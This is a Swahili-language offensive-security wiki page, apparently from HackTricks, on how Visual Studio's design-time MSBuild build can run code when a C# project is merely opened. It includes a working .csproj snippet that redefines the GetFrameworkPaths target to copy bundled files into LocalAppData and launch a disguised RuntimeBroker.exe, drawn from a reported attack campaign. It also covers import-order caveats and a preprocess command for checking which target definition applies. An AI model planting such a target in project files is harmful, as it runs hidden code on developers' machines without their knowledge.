# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Utekelezaji wa MSBuild wa Wakati wa Ubunifu wa Mradi wa Visual Studio

{{#include ../banners/hacktricks-training.md}}

Kufungua mradi wa C# katika Visual Studio si kitendo cha kusoma tu. Build ya wakati wa ubunifu wake huendesha malengo ya MSBuild yaliyotajwa ili kuanzisha IntelliSense, marejeleo na utatuzi wa hitilafu **kabla** msanidi programu hajachagua Build au Run. `GetFrameworkPaths` ni mojawapo ya malengo hayo. Mradi unaolifafanua upya unaweza kubadilisha upakiaji wa mradi kuwa utekelezaji wa msimbo katika muktadha wa mtumiaji bila kubofya payload kando.<sup>[[1]](#references)[[2]](#references)</sup>

Mradi ulioripotiwa ulitangaza faili za rasilimali, kisha ukatumia `MakeDir`, `Copy` na `Exec` ndani ya lengo lake lililobadilishwa ili kuweka payload iliyokuwa pamoja nao katika eneo lingine na kuizindua. Dondoo hili lililofupishwa huhifadhi njia ya utekelezaji iliyoonyeshwa kwenye Kielelezo cha 6 cha chanzo; linapaswa kuwekwa ndani ya `.csproj`, si katika faili ya XML ya kujitegemea.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Mpangilio wa uingizaji ni muhimu:** MSBuild hutumia *ufafanuzi wa mwisho* wa lengo. Lengo lililoandikwa kwenye faili ya mradi halina uhakika wa kuchukua nafasi ya lengo la Microsoft ikiwa uingizaji wa baadaye utalifafanua upya. Miradi ya mtindo wa SDK inayotumia `<Project Sdk="...">` huingiza malengo ya SDK kwa njia isiyo dhahiri baada ya sehemu ya mwili wa mradi, kwa hivyo kagua mpangilio wa uingizaji uliotathminiwa badala ya kudhani kuwa ubatilishaji huu mahususi utafanya kazi katika kila mradi. `MSBuild.exe -preprocess:expanded.xml project.csproj` hupanua uingizaji bila kujenga mradi na inaweza kusaidia kupata ufafanuzi halisi wa lengo unaotumika.<sup>[[3]](#references)[[4]](#references)</sup>

Huu ni uso wa utekelezaji wa miradi ya wasanidi programu, si usakinishaji wa kiendelezi cha VSIX wala upandishaji wa haki peke yake. Ikiwa faili inayoweza kutekelezwa iliyowekwa inatumia `.exe.config` au DLL hasidi iliyo karibu nayo, endelea na [Utekaji wa AppDomainManager na upakiaji pembeni wa DLL](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Unit 42 - Kampeni ya Blinder Tunnel inalenga miundombinu ya Iraq](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Ujumuishaji wa Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Malengo ya MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Marejeleo ya mstari wa amri wa MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
